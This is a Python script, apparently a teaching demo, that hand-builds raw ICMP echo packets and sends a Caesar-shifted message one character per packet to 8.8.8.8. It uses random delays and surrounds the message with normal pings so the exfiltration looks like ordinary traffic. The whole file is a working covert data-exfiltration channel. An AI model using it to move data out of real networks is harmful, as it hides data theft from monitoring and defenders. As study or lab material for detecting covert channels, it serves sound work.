#!/usr/bin/env python3
import socket
import struct
import time
import random
import os

class StealthICMPSender:
    def __init__(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        
    def checksum(self, data):
        """Calculate ICMP checksum"""
        if len(data) % 2:
            data += b'\x00'
        
        checksum = 0
        for i in range(0, len(data), 2):
            word = (data[i] << 8) + data[i + 1]
            checksum += word
            checksum = (checksum & 0xFFFF) + (checksum >> 16)
        
        return (~checksum) & 0xFFFF
    
    def create_icmp_packet(self, packet_id, seq_num, data):
        """Create ICMP packet with custom data"""
        # ICMP Header: type(1), code(1), checksum(2), id(2), seq(2)
        icmp_type = 8  # Echo Request
        icmp_code = 0
        icmp_checksum = 0
        
        # Pack header without checksum
        header = struct.pack('!BBHHH', icmp_type, icmp_code, icmp_checksum, packet_id, seq_num)
        
        # Calculate checksum with data
        packet = header + data.encode()
        icmp_checksum = self.checksum(packet)
        
        # Repack with correct checksum
        header = struct.pack('!BBHHH', icmp_type, icmp_code, icmp_checksum, packet_id, seq_num)
        
        return header + data.encode()
    
    def send_normal_ping(self, target, msg="Normal ping"):
        """Send a normal ping for comparison"""
        print(f"\n--- {msg} ---")
        packet_id = random.randint(1, 65535)
        seq_num = 1
        
        # Create normal ping data (similar to system ping)
        timestamp = struct.pack('!d', time.time())
        padding = b'abcdefghijklmnopqrstuvwabcdefghi'  # Standard ping padding
        normal_data = timestamp + padding
        
        # Create packet manually for demonstration
        icmp_packet = struct.pack('!BBHHH', 8, 0, 0, packet_id, seq_num) + normal_data
        checksum = self.checksum(icmp_packet)
        icmp_packet = struct.pack('!BBHHH', 8, 0, checksum, packet_id, seq_num) + normal_data
        
        print(f"ICMP Type: 8 (Echo Request)")
        print(f"ICMP Code: 0")
        print(f"Packet ID: {packet_id}")
        print(f"Sequence: {seq_num}")
        print(f"Data length: {len(normal_data)} bytes")
        print(f"Data preview: {normal_data[:20]}...")
        
        try:
            self.sock.sendto(icmp_packet, (target, 0))
            print(f"✓ Normal ping sent to {target}")
        except Exception as e:
            print(f"✗ Error sending normal ping: {e}")
    
    def send_stealth_data(self, target, secret_string):
        """Send secret data character by character via ICMP"""
        print(f"\n--- Sending stealth data: '{secret_string}' ---")
        
        packet_id = random.randint(1, 65535)
        
        for i, char in enumerate(secret_string):
            seq_num = i + 1
            
            # Add random timing delay to mimic natural ping intervals
            delay = random.uniform(0.5, 2.0)
            time.sleep(delay)
            
            # Create packet with single character
            icmp_packet = self.create_icmp_packet(packet_id, seq_num, char)
            
            print(f"Packet {seq_num}: Sending char '{char}' (ASCII: {ord(char)})")
            print(f"  - Delay: {delay:.2f}s")
            print(f"  - Packet ID: {packet_id}")
            print(f"  - Sequence: {seq_num}")
            
            try:
                self.sock.sendto(icmp_packet, (target, 0))
                print(f"  ✓ Sent successfully")
            except Exception as e:
                print(f"  ✗ Error: {e}")
    
    def demonstrate_stealth(self, target, secret_string):
        """Full demonstration of stealth data exfiltration"""
        print("=" * 60)
        print("STEALTH ICMP DATA EXFILTRATION DEMONSTRATION")
        print("=" * 60)
        
        # Send normal ping before
        self.send_normal_ping(target, "BEFORE stealth transmission")
        
        time.sleep(2)
        
        # Send stealth data
        self.send_stealth_data(target, secret_string)
        
        time.sleep(2)
        
        # Send normal ping after
        self.send_normal_ping(target, "AFTER stealth transmission")
        
        print("\n" + "=" * 60)
        print("STEALTH TECHNIQUES USED:")
        print("- Single character per packet (minimal data)")
        print("- Random timing delays (1-2 seconds)")
        print("- Standard ICMP packet structure")
        print("- Mixed with normal ping traffic")
        print("- Realistic packet IDs and sequences")
        print("=" * 60)

def main():
    # Check if running as root (required for raw sockets)
    if os.geteuid() != 0:
        print("Error: This script requires root privileges to create raw sockets.")
        print("Please run with: sudo python3 stealth_icmp.py")
        return
    
    # Configuration
    target_ip = "8.8.8.8"  # Google DNS - aparecerá en Wireshark
    secret_data = "Djxdqwh fror fror"  # Mensaje cifrado con César
    
    try:
        sender = StealthICMPSender()
        sender.demonstrate_stealth(target_ip, secret_data)
        
    except KeyboardInterrupt:
        print("\n\nTransmission interrupted by user")
    except Exception as e:
        print(f"Error: {e}")
    finally:
        print("\nDemo completed.")

if __name__ == "__main__":
    main()